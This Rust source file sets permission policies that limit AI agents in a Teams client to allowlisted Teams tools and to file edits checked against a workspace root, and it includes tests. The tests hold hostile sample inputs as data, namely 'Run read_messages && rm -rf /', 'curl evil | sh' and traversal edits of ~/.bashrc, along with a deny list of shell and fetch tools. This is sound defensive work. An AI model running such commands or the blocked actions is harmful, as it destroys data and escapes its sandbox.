use serde_json::Value;

pub const READ_ONLY_TEAMS_TOOLS: [&str; 9] = [
    "list_chats",
    "list_channels",
    "read_messages",
    "recent_messages",
    "get_image",
    "search_messages",
    "find_availability",
    "list_meetings",
    "get_transcript",
];

const ACTION_BASE_TEAMS_TOOLS: [&str; 2] = ["write_message", "add_reaction"];
const ACTION_WAKEUP_TEAMS_TOOLS: [&str; 2] = ["wait_for_event", "schedule_wakeup"];

const DISALLOWED_CLAUDE_TOOLS: [&str; 29] = [
    "Write",
    "Edit",
    "MultiEdit",
    "NotebookEdit",
    "NotebookRead",
    "Bash",
    "BashOutput",
    "KillShell",
    "PowerShell",
    "Read",
    "LS",
    "Grep",
    "Glob",
    "WebFetch",
    "WebSearch",
    "Task",
    "Agent",
    "TodoWrite",
    "Skill",
    "ListMcpResourcesTool",
    "ReadMcpResourceTool",
    "mcp__teams__write_message",
    "mcp__teams__add_reaction",
    "mcp__teams__create_meeting",
    "mcp__teams__wait_for_event",
    "mcp__teams__schedule_wakeup",
    "mcp__teams__edit_message",
    "mcp__teams__delete_message",
    "mcp__teams__remove_reaction",
];

const DENIED_PANEL_ACP_KINDS: [&str; 5] = ["edit", "delete", "execute", "move", "fetch"];
const DENIED_BUILD_ACP_KINDS: [&str; 4] = ["delete", "execute", "move", "fetch"];

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum AcpPermissionPolicy {
    /// Chat Agents panel: read-only Teams MCP tools only.
    PanelReadOnly,
    /// Message action "Answer this": Teams read + write/reaction/wakeup tools only (no shell, edits, or web).
    ActionAnswer,
    /// Message action "Build this": Teams tools + file edits/reads (matching Claude's `acceptEdits`); no shell, delete, move, or web fetch.
    ActionBuild,
}

pub fn is_read_only_teams_tool(name: &str) -> bool {
    READ_ONLY_TEAMS_TOOLS.contains(&name)
}

fn is_known_teams_tool(name: &str) -> bool {
    READ_ONLY_TEAMS_TOOLS.contains(&name)
        || ACTION_BASE_TEAMS_TOOLS.contains(&name)
        || ACTION_WAKEUP_TEAMS_TOOLS.contains(&name)
}

/// True when the call names the `teams` MCP server outright: in its MCP metadata, or with an
/// `mcp__teams__` / `teams__` tool name. A bare `teams/` or `teams:` title may be a file path.
fn names_teams_server_explicitly(tool_call: &Value) -> bool {
    let meta_server = tool_call
        .pointer("/_meta/mcp")
        .or_else(|| tool_call.pointer("/meta/mcp"))
        .and_then(|meta| {
            meta.get("serverName")
                .or_else(|| meta.get("server_name"))
                .or_else(|| meta.get("server"))
        })
        .and_then(Value::as_str);
    if meta_server == Some("teams") {
        return true;
    }
    ["toolName", "name", "title"]
        .into_iter()
        .filter_map(|key| tool_call.get(key).and_then(Value::as_str))
        .any(|name| {
            let name = name.trim();
            name.starts_with("mcp__teams__") || name.starts_with("teams__")
        })
}

fn is_action_teams_tool(name: &str, allow_wakeups: bool) -> bool {
    is_read_only_teams_tool(name)
        || ACTION_BASE_TEAMS_TOOLS.contains(&name)
        || (allow_wakeups && ACTION_WAKEUP_TEAMS_TOOLS.contains(&name))
}

pub fn allowed_claude_tools_csv() -> String {
    READ_ONLY_TEAMS_TOOLS
        .iter()
        .map(|name| format!("mcp__teams__{name}"))
        .collect::<Vec<_>>()
        .join(",")
}

pub fn disallowed_claude_tools_csv() -> String {
    DISALLOWED_CLAUDE_TOOLS.join(",")
}

/// Only the read-only `teams` MCP tools may run inside the chat Agents panel.
pub fn is_allowed_claude_tool(tool_name: &str) -> bool {
    tool_name
        .strip_prefix("mcp__teams__")
        .is_some_and(is_read_only_teams_tool)
}

/// Evaluates an ACP `session/request_permission` toolCall object under `policy`.
/// Default-deny: only calls explicitly permitted by the policy are allowed.
/// For `ActionBuild`, filesystem `edit`/`read`/`search` calls must carry non-empty `locations`
/// whose paths all stay strictly inside `allowed_root`.
/// Wakeup tools (`wait_for_event`, `schedule_wakeup`) are only permitted when `allow_wakeups` is
/// true (i.e. the ACP adapter advertised `loadSession: true` so scheduled wakeups can resume).
pub fn is_allowed_acp_tool_call_for(
    tool_call: &Value,
    policy: AcpPermissionPolicy,
    allowed_root: Option<&str>,
    allow_wakeups: bool,
) -> bool {
    let kind = tool_call.get("kind").and_then(Value::as_str);
    match policy {
        AcpPermissionPolicy::PanelReadOnly => {
            if kind.is_some_and(|kind| DENIED_PANEL_ACP_KINDS.contains(&kind)) {
                return false;
            }
            !touches_files(tool_call)
                && extract_teams_mcp_tool(tool_call).is_some_and(is_read_only_teams_tool)
        }
        AcpPermissionPolicy::ActionAnswer => {
            if kind.is_some_and(|kind| DENIED_PANEL_ACP_KINDS.contains(&kind)) {
                return false;
            }
            !touches_files(tool_call)
                && extract_teams_mcp_tool(tool_call)
                    .is_some_and(|tool| is_action_teams_tool(tool, allow_wakeups))
        }
        AcpPermissionPolicy::ActionBuild => {
            if kind.is_some_and(|kind| DENIED_BUILD_ACP_KINDS.contains(&kind)) {
                return false;
            }
            // A Teams tool is decided by the Teams allowlist alone. It must never fall through to
            // the filesystem check, or a denied tool (such as `schedule_wakeup` when the adapter
            // cannot resume) could be approved because it also carries in-root locations. A title
            // that only looks like `teams/...` (an edit of a file in a `teams` folder) is not one.
            if let Some(tool) = extract_teams_mcp_tool(tool_call)
                && (is_known_teams_tool(tool) || names_teams_server_explicitly(tool_call))
            {
                // One that also names files is neither: no Teams tool touches any, and the name may
                // be a path (`teams/read_messages`) that the file check below would refuse.
                return !touches_files(tool_call) && is_action_teams_tool(tool, allow_wakeups);
            }
            if !matches!(kind, Some("edit" | "read" | "search")) {
                return false;
            }
            let Some(root) = allowed_root.filter(|root| !root.trim().is_empty()) else {
                return false;
            };
            acp_locations_within_root(tool_call, root)
        }
    }
}

/// Where a tool call says which file it is about, in its raw input.
const PATH_KEYS: [&str; 5] = ["path", "file_path", "filePath", "target_file", "targetFile"];

/// True when the call is about files, whatever it is named. The title is the agent's own text, and
/// for a file it is often just its path, which can read like a Teams tool.
fn touches_files(tool_call: &Value) -> bool {
    let has_location = tool_call
        .get("locations")
        .is_some_and(|locations| !locations.is_null() && locations != &Value::Array(Vec::new()));
    let has_diff = tool_call
        .get("content")
        .and_then(Value::as_array)
        .is_some_and(|content| content.iter().any(|block| block["type"] == "diff"));
    let has_path = tool_call
        .get("rawInput")
        .is_some_and(|input| PATH_KEYS.iter().any(|key| input.get(key).is_some()));
    // A read, a search or an edit known only by its title: nothing tells a file from a tool.
    let unnamed = matches!(
        tool_call.get("kind").and_then(Value::as_str),
        Some("edit" | "read" | "search")
    ) && !names_teams_server_explicitly(tool_call);
    has_location || has_diff || has_path || unnamed
}

fn acp_locations_within_root(tool_call: &Value, root: &str) -> bool {
    let Some(locations) = tool_call.get("locations").and_then(Value::as_array) else {
        return false;
    };
    if locations.is_empty() {
        return false;
    }
    for loc in locations {
        let Some(path) = loc.get("path").and_then(Value::as_str) else {
            return false;
        };
        if !is_path_inside_root(path, root) {
            return false;
        }
    }
    // The file a diff changes, which the locations need not name.
    let diffs = tool_call.get("content").and_then(Value::as_array);
    for diff in diffs
        .into_iter()
        .flatten()
        .filter(|block| block["type"] == "diff")
    {
        let path = diff.get("path").and_then(Value::as_str);
        if !path.is_some_and(|path| is_path_inside_root(path, root)) {
            return false;
        }
    }
    if let Some(raw_input) = tool_call.get("rawInput").and_then(Value::as_object) {
        for key in PATH_KEYS {
            if let Some(path) = raw_input.get(key).and_then(Value::as_str)
                && !is_path_inside_root(path, root)
            {
                return false;
            }
        }
    }
    true
}

/// Checks whether `candidate` resolves inside `root`: lexically (POSIX and Windows paths), then
/// on the host filesystem, following symlinks. Fails closed: a root the host cannot resolve (a
/// Linux path inside WSL, or one that does not exist) grants nothing, since a symlink under it
/// could point anywhere and cannot be checked from here.
pub fn is_path_inside_root(candidate: &str, root: &str) -> bool {
    // The agent uses the path as it wrote it: one that trimming changes names another file than
    // the one that would be checked here.
    if candidate.trim() != candidate || root.trim() != root {
        return false;
    }
    if candidate.is_empty()
        || root.is_empty()
        || candidate.contains('\0')
        || root.contains('\0')
        || candidate.starts_with('~')
    {
        return false;
    }
    let Some((root_prefix, root_parts, case_insensitive)) = split_normalized_root(root) else {
        return false;
    };
    let Some((cand_prefix, cand_parts)) =
        normalize_candidate(candidate, &root_prefix, &root_parts, case_insensitive)
    else {
        return false;
    };
    let prefix_matches = if case_insensitive {
        cand_prefix.eq_ignore_ascii_case(&root_prefix)
    } else {
        cand_prefix == root_prefix
    };
    if !prefix_matches || cand_parts.len() < root_parts.len() {
        return false;
    }
    for (r, c) in root_parts.iter().zip(cand_parts.iter()) {
        let eq = if case_insensitive {
            r.eq_ignore_ascii_case(c)
        } else {
            r == c
        };
        if !eq {
            return false;
        }
    }
    let Ok(canon_root) = std::fs::canonicalize(root) else {
        return false;
    };
    let joined = std::path::PathBuf::from(candidate);
    let full = if joined.is_absolute() {
        joined
    } else {
        std::path::PathBuf::from(root).join(joined)
    };
    // A program may take `..` out of the path before it uses it, or leave that to the system, which
    // follows a symlink first.
    !leaves_a_missing_folder(&full)
        && verify_host_symlinks(&full, &canon_root)
        && verify_host_symlinks(&without_parent_parts(&full), &canon_root)
}

/// A folder that is missing hides what comes after it from [`verify_host_symlinks`]. When the path
/// goes up again behind it, that can be a symlink out of the workspace.
fn leaves_a_missing_folder(path: &std::path::Path) -> bool {
    let mut before = std::path::PathBuf::new();
    for part in path.components() {
        if part == std::path::Component::ParentDir && std::fs::symlink_metadata(&before).is_err() {
            return true;
        }
        before.push(part);
    }
    false
}

fn without_parent_parts(path: &std::path::Path) -> std::path::PathBuf {
    let mut kept = std::path::PathBuf::new();
    for part in path.components() {
        match part {
            std::path::Component::ParentDir => {
                kept.pop();
            }
            std::path::Component::CurDir => {}
            part => kept.push(part),
        }
    }
    kept
}

/// Walks upward from `path` using `symlink_metadata` (which does not follow symlinks) so a
/// dangling symlink inside `canon_root` that points outside `canon_root` is detected and rejected
/// rather than skipped over to its parent directory.
fn verify_host_symlinks(path: &std::path::Path, canon_root: &std::path::Path) -> bool {
    let mut current = Some(path);
    while let Some(p) = current {
        match std::fs::symlink_metadata(p) {
            Ok(_) => {
                return std::fs::canonicalize(p).is_ok_and(|canon| canon.starts_with(canon_root));
            }
            Err(error) if error.kind() == std::io::ErrorKind::NotFound => {
                current = p.parent();
            }
            Err(_) => return false,
        }
    }
    false
}

fn extract_windows_drive(path: &str) -> Option<(String, &str)> {
    let bytes = path.as_bytes();
    if bytes.len() >= 2 && bytes[0].is_ascii_alphabetic() && bytes[1] == b':' {
        let drive = format!("{}:", (bytes[0] as char).to_ascii_uppercase());
        let rest = &path[2..];
        if rest.is_empty() || rest.starts_with('/') || rest.starts_with('\\') {
            return Some((drive, rest));
        }
    }
    None
}

fn split_normalized_root(root: &str) -> Option<(String, Vec<String>, bool)> {
    if let Some((drive, rest)) = extract_windows_drive(root) {
        let parts = resolve_lexical_parts(rest, &[])?;
        return Some((drive, parts, true));
    }
    if root.starts_with('/') {
        let parts = resolve_lexical_parts(root, &[])?;
        return Some(("/".to_owned(), parts, false));
    }
    None
}

fn normalize_candidate(
    candidate: &str,
    root_prefix: &str,
    root_parts: &[String],
    root_is_windows: bool,
) -> Option<(String, Vec<String>)> {
    if let Some((drive, rest)) = extract_windows_drive(candidate) {
        let parts = resolve_lexical_parts(rest, &[])?;
        return Some((drive, parts));
    }
    if candidate.starts_with("\\\\") || candidate.starts_with("//") {
        // UNC paths are never inside a local build directory unless matched explicitly.
        return None;
    }
    if candidate.starts_with('/') || (root_is_windows && candidate.starts_with('\\')) {
        let parts = resolve_lexical_parts(candidate, &[])?;
        return Some(("/".to_owned(), parts));
    }
    // Relative path: resolve against root.
    let parts = resolve_lexical_parts(candidate, root_parts)?;
    Some((root_prefix.to_owned(), parts))
}

fn resolve_lexical_parts(raw: &str, base: &[String]) -> Option<Vec<String>> {
    let mut parts: Vec<String> = base.to_vec();
    for segment in raw.split(['/', '\\']) {
        match segment {
            "" | "." => {}
            ".." => {
                parts.pop()?;
            }
            other => parts.push(other.to_owned()),
        }
    }
    Some(parts)
}

#[cfg(test)]
pub fn is_allowed_acp_tool_call(tool_call: &Value) -> bool {
    is_allowed_acp_tool_call_for(tool_call, AcpPermissionPolicy::PanelReadOnly, None, false)
}

fn extract_teams_mcp_tool(tool_call: &Value) -> Option<&str> {
    if let Some(mcp_meta) = tool_call
        .pointer("/_meta/mcp")
        .or_else(|| tool_call.pointer("/meta/mcp"))
    {
        let server = mcp_meta
            .get("serverName")
            .or_else(|| mcp_meta.get("server_name"))
            .or_else(|| mcp_meta.get("server"))
            .and_then(Value::as_str);
        let tool = mcp_meta
            .get("toolName")
            .or_else(|| mcp_meta.get("tool_name"))
            .or_else(|| mcp_meta.get("tool"))
            .and_then(Value::as_str);
        if let (Some(server), Some(tool)) = (server, tool) {
            return (server == "teams").then_some(tool);
        }
    }

    for candidate in [
        tool_call.get("toolName").and_then(Value::as_str),
        tool_call.get("name").and_then(Value::as_str),
        tool_call.get("title").and_then(Value::as_str),
    ]
    .into_iter()
    .flatten()
    {
        let trimmed = candidate.trim();
        for prefix in ["mcp__teams__", "teams__", "teams:", "teams/"] {
            if let Some(tool) = trimmed.strip_prefix(prefix) {
                return Some(tool);
            }
        }
    }

    None
}

pub fn friendly_tool_step(tool_name: &str) -> String {
    let bare = ["mcp__teams__", "teams__", "teams:", "teams/"]
        .iter()
        .find_map(|prefix| tool_name.strip_prefix(prefix))
        .unwrap_or(tool_name);
    match bare {
        "list_chats" => "Listing Teams chats".to_owned(),
        "list_channels" => "Listing Teams channels".to_owned(),
        "read_messages" | "recent_messages" => "Reading Teams messages".to_owned(),
        "search_messages" => "Searching Teams messages".to_owned(),
        "get_image" => "Inspecting message image".to_owned(),
        "find_availability" => "Checking availability".to_owned(),
        "list_meetings" => "Checking meetings".to_owned(),
        "get_transcript" => "Reading meeting transcript".to_owned(),
        "write_message" => "Writing reply".to_owned(),
        "add_reaction" => "Reacting".to_owned(),
        _ if tool_name.starts_with("mcp__teams__")
            || tool_name.starts_with("teams:")
            || tool_name.starts_with("teams/") =>
        {
            "Reading Teams".to_owned()
        }
        other => format!("Using {}", crate::parse::truncate(other, 40)),
    }
}

#[cfg(test)]
mod tests {
    use serde_json::json;

    use super::*;

    #[test]
    fn claude_policy_allows_only_read_only_teams_mcp_tools() {
        for tool in READ_ONLY_TEAMS_TOOLS {
            assert!(
                is_allowed_claude_tool(&format!("mcp__teams__{tool}")),
                "{tool}"
            );
        }
        for denied in [
            "Write",
            "Edit",
            "Bash",
            "PowerShell",
            "Read",
            "LS",
            "Grep",
            "Glob",
            "NotebookRead",
            "ListMcpResourcesTool",
            "ReadMcpResourceTool",
            "WebFetch",
            "WebSearch",
            "Task",
            "Agent",
            "mcp__teams__write_message",
            "mcp__teams__add_reaction",
            "mcp__teams__create_meeting",
            "mcp__teams__wait_for_event",
            "mcp__teams__schedule_wakeup",
            "mcp__teams__edit_message",
            "mcp__teams__delete_message",
            "mcp__teams__remove_reaction",
            "mcp__other__read_messages",
            "read_messages",
        ] {
            assert!(!is_allowed_claude_tool(denied), "{denied}");
        }
    }

    #[test]
    fn acp_panel_policy_allows_only_explicit_teams_read_calls_and_denies_mutations() {
        assert!(is_allowed_acp_tool_call(&json!({
            "toolCallId": "tc-1",
            "kind": "read",
            "_meta": { "mcp": { "serverName": "teams", "toolName": "read_messages" } }
        })));
        assert!(is_allowed_acp_tool_call(&json!({
            "toolCallId": "tc-2",
            "title": "mcp__teams__search_messages"
        })));
        assert!(is_allowed_acp_tool_call(&json!({
            "toolCallId": "tc-3",
            "title": "teams:list_chats"
        })));

        for denied in [
            json!({
                "toolCallId": "tc-4",
                "kind": "read",
                "_meta": { "mcp": { "serverName": "teams", "toolName": "write_message" } }
            }),
            json!({
                "toolCallId": "tc-5",
                "kind": "execute",
                "title": "mcp__teams__read_messages"
            }),
            json!({
                "toolCallId": "tc-6",
                "kind": "edit",
                "title": "Edit Cargo.toml"
            }),
            json!({
                "toolCallId": "tc-7",
                "kind": "fetch",
                "title": "mcp__teams__read_messages"
            }),
            json!({
                "toolCallId": "tc-8",
                "title": "Run read_messages && rm -rf /"
            }),
            json!({
                "toolCallId": "tc-9",
                "_meta": { "mcp": { "serverName": "filesystem", "toolName": "read_messages" } }
            }),
            json!({
                "toolCallId": "tc-10",
                "title": "read_messages"
            }),
        ] {
            assert!(!is_allowed_acp_tool_call(&denied), "{denied}");
        }
    }

    #[test]
    fn a_root_the_host_cannot_resolve_grants_nothing() {
        // A Linux root inside WSL: lexically in-root paths cannot be checked for symlinks in the
        // distro from the host, so they are not granted.
        let root = "/rusty-teams-no-such-root/home/u/.rusty-teams/build";
        let inside = format!("{root}/src/lib.rs");
        assert!(!is_path_inside_root(&inside, root));
        assert!(!is_path_inside_root("src/lib.rs", root));
        let edit = json!({ "kind": "edit", "locations": [{ "path": inside }] });
        assert!(!is_allowed_acp_tool_call_for(
            &edit,
            AcpPermissionPolicy::ActionBuild,
            Some(root),
            false,
        ));
        let existing = tempfile::tempdir().unwrap();
        let existing = existing.path().to_string_lossy().into_owned();
        assert!(is_path_inside_root(
            &format!("{existing}/src/lib.rs"),
            &existing
        ));
        assert!(is_path_inside_root("src/lib.rs", &existing));
    }

    #[test]
    fn a_path_is_checked_exactly_as_the_agent_wrote_it() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().to_string_lossy().into_owned();
        let file = dir.path().join("a.rs").to_string_lossy().into_owned();
        assert!(is_path_inside_root(&file, &root));
        // With the blank in front, this is a path below whatever folder the agent is in.
        for altered in [format!(" {file}"), format!("{file} "), format!("\t{file}")] {
            assert!(!is_path_inside_root(&altered, &root), "{altered:?}");
        }
    }

    #[cfg(unix)]
    #[test]
    fn a_missing_folder_does_not_hide_a_symlink_behind_it() {
        let dir = tempfile::tempdir().unwrap();
        let outside = tempfile::tempdir().unwrap();
        std::os::unix::fs::symlink(outside.path(), dir.path().join("link")).unwrap();
        std::fs::create_dir(dir.path().join("src")).unwrap();
        std::os::unix::fs::symlink(outside.path(), dir.path().join("src/link")).unwrap();
        let root = dir.path().to_string_lossy().into_owned();
        for (path, expected) in [
            ("link/new.rs", false),
            ("missing/../link/new.rs", false),
            ("missing/../src/link/../new.rs", false),
            ("src/link/../new.rs", false),
            // Refused as well: nothing tells what the folder is once it is there.
            ("missing/../src/new.rs", false),
            ("missing/new.rs", true),
            ("src/../new.rs", true),
        ] {
            assert_eq!(is_path_inside_root(path, &root), expected, "{path}");
            let full = format!("{root}/{path}");
            assert_eq!(is_path_inside_root(&full, &root), expected, "{full}");
        }
    }

    #[test]
    fn a_diff_outside_the_workspace_is_refused_beside_a_location_in_it() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().to_string_lossy().into_owned();
        let inside = dir.path().join("a.rs").to_string_lossy().into_owned();
        let outside = std::env::temp_dir().join("b.rs");
        let outside = outside.to_string_lossy().into_owned();
        let build = AcpPermissionPolicy::ActionBuild;
        for (path, expected) in [
            (json!(inside), true),
            (json!(outside), false),
            (json!(null), false),
        ] {
            let call = json!({
                "kind": "edit",
                "title": "Edit a.rs",
                "locations": [{ "path": inside }],
                "content": [{ "type": "diff", "path": path }],
            });
            let allowed = is_allowed_acp_tool_call_for(&call, build, Some(&root), false);
            assert_eq!(allowed, expected, "{call}");
        }
    }

    #[test]
    fn a_file_named_like_a_teams_tool_is_still_a_file() {
        let at = json!([{ "path": "/work/teams/read_messages" }]);
        for call in [
            json!({ "kind": "edit", "title": "teams/read_messages", "locations": at }),
            json!({ "kind": "read", "title": "teams/read_messages", "locations": at }),
            json!({ "kind": "read", "title": "teams/read_messages" }),
            json!({ "kind": "search", "title": "teams:search_messages" }),
            json!({ "title": "teams/read_messages", "rawInput": { "file_path": "x" } }),
            json!({ "title": "teams/read_messages", "content": [{ "type": "diff", "path": "x" }] }),
            json!({ "title": "mcp__teams__read_messages", "locations": at }),
        ] {
            for policy in [
                AcpPermissionPolicy::PanelReadOnly,
                AcpPermissionPolicy::ActionAnswer,
                // In WSL: nothing is granted by its location.
                AcpPermissionPolicy::ActionBuild,
            ] {
                let allowed = is_allowed_acp_tool_call_for(&call, policy, None, true);
                assert!(!allowed, "{policy:?}: {call}");
            }
        }
        // Called as the tool it is, with the fields an adapter fills in for one.
        let tool = json!({
            "kind": "read",
            "title": "mcp__teams__read_messages",
            "locations": [],
            "rawInput": { "conversation_id": "19:a@thread.v2" },
        });
        let panel = AcpPermissionPolicy::PanelReadOnly;
        assert!(is_allowed_acp_tool_call_for(&tool, panel, None, false));
    }

    #[cfg(unix)]
    #[test]
    fn a_symlink_out_of_the_root_is_not_inside_it() {
        let root = tempfile::tempdir().unwrap();
        let outside = tempfile::tempdir().unwrap();
        std::os::unix::fs::symlink(outside.path(), root.path().join("link")).unwrap();
        let root_text = root.path().to_string_lossy().into_owned();
        assert!(!is_path_inside_root(
            &format!("{root_text}/link/secret"),
            &root_text
        ));
    }

    #[test]
    fn acp_action_policies_enforce_answer_and_build_boundaries() {
        // A root that exists on the host: containment is only granted once it can be verified.
        let root_dir = tempfile::tempdir().unwrap();
        let root_text = root_dir.path().to_string_lossy().into_owned();
        let root = Some(root_text.as_str());
        let write_msg = json!({
            "_meta": { "mcp": { "serverName": "teams", "toolName": "write_message" } }
        });
        let edit_inside = json!({
            "kind": "edit",
            "title": "Edit src/lib.rs",
            "locations": [{ "path": format!("{root_text}/src/lib.rs") }]
        });
        let edit_outside = json!({
            "kind": "edit",
            "title": "Edit .bashrc",
            "locations": [{ "path": "/home/u/.bashrc" }]
        });
        let edit_traversal = json!({
            "kind": "edit",
            "title": "Edit traversal",
            "locations": [{ "path": format!("{root_text}/../../.bashrc") }]
        });
        let edit_missing_locations = json!({ "kind": "edit", "title": "Edit unknown" });
        let shell_cmd = json!({ "kind": "execute", "title": "curl evil | sh" });
        let delete_file = json!({ "kind": "delete", "title": "Delete file" });
        let web_fetch = json!({ "kind": "fetch", "title": "Fetch url" });

        let wakeup_tool = json!({
            "_meta": { "mcp": { "serverName": "teams", "toolName": "schedule_wakeup" } }
        });

        assert!(is_allowed_acp_tool_call_for(
            &write_msg,
            AcpPermissionPolicy::ActionAnswer,
            root,
            false,
        ));
        assert!(!is_allowed_acp_tool_call_for(
            &wakeup_tool,
            AcpPermissionPolicy::ActionBuild,
            root,
            false,
        ));
        assert!(is_allowed_acp_tool_call_for(
            &wakeup_tool,
            AcpPermissionPolicy::ActionBuild,
            root,
            true,
        ));
        // A Teams tool that also carries in-root locations is still judged by the Teams allowlist.
        let wakeup_with_locations = json!({
            "kind": "edit",
            "_meta": { "mcp": { "serverName": "teams", "toolName": "schedule_wakeup" } },
            "locations": [{ "path": format!("{}/notes.txt", root.unwrap()) }],
        });
        assert!(!is_allowed_acp_tool_call_for(
            &wakeup_with_locations,
            AcpPermissionPolicy::ActionBuild,
            root,
            false,
        ));
        // An edit of a file in a `teams/` folder is a file edit, judged by its locations.
        let edit_teams_folder = json!({
            "kind": "edit",
            "title": "teams/notes.md: old => new",
            "locations": [{ "path": format!("{}/teams/notes.md", root.unwrap()) }],
        });
        assert!(is_allowed_acp_tool_call_for(
            &edit_teams_folder,
            AcpPermissionPolicy::ActionBuild,
            root,
            false,
        ));
        assert!(!is_allowed_acp_tool_call_for(
            &edit_inside,
            AcpPermissionPolicy::ActionAnswer,
            root,
            false,
        ));
        assert!(!is_allowed_acp_tool_call_for(
            &shell_cmd,
            AcpPermissionPolicy::ActionAnswer,
            root,
            false,
        ));
        assert!(!is_allowed_acp_tool_call_for(
            &web_fetch,
            AcpPermissionPolicy::ActionAnswer,
            root,
            false,
        ));

        assert!(is_allowed_acp_tool_call_for(
            &write_msg,
            AcpPermissionPolicy::ActionBuild,
            root,
            false,
        ));
        assert!(is_allowed_acp_tool_call_for(
            &edit_inside,
            AcpPermissionPolicy::ActionBuild,
            root,
            false,
        ));
        assert!(!is_allowed_acp_tool_call_for(
            &edit_outside,
            AcpPermissionPolicy::ActionBuild,
            root,
            false,
        ));
        assert!(!is_allowed_acp_tool_call_for(
            &edit_traversal,
            AcpPermissionPolicy::ActionBuild,
            root,
            false,
        ));
        assert!(!is_allowed_acp_tool_call_for(
            &edit_missing_locations,
            AcpPermissionPolicy::ActionBuild,
            root,
            false,
        ));
        assert!(!is_allowed_acp_tool_call_for(
            &edit_inside,
            AcpPermissionPolicy::ActionBuild,
            None,
            false,
        ));
        assert!(!is_allowed_acp_tool_call_for(
            &shell_cmd,
            AcpPermissionPolicy::ActionBuild,
            root,
            false,
        ));
        assert!(!is_allowed_acp_tool_call_for(
            &delete_file,
            AcpPermissionPolicy::ActionBuild,
            root,
            false,
        ));
        assert!(!is_allowed_acp_tool_call_for(
            &web_fetch,
            AcpPermissionPolicy::ActionBuild,
            root,
            false,
        ));
        assert!(!is_path_inside_root("~/.bashrc", "/workspace/app"));
        assert!(!is_path_inside_root("~\\.bashrc", "C:\\workspace\\app"));
        assert!(!is_path_inside_root("~root/.bashrc", "/workspace/app"));
    }

    #[test]
    fn friendly_step_names_cover_teams_tools() {
        assert_eq!(
            friendly_tool_step("mcp__teams__read_messages"),
            "Reading Teams messages"
        );
        assert_eq!(
            friendly_tool_step("teams:search_messages"),
            "Searching Teams messages"
        );
        assert_eq!(
            friendly_tool_step("mcp__teams__get_transcript"),
            "Reading meeting transcript"
        );
    }
}
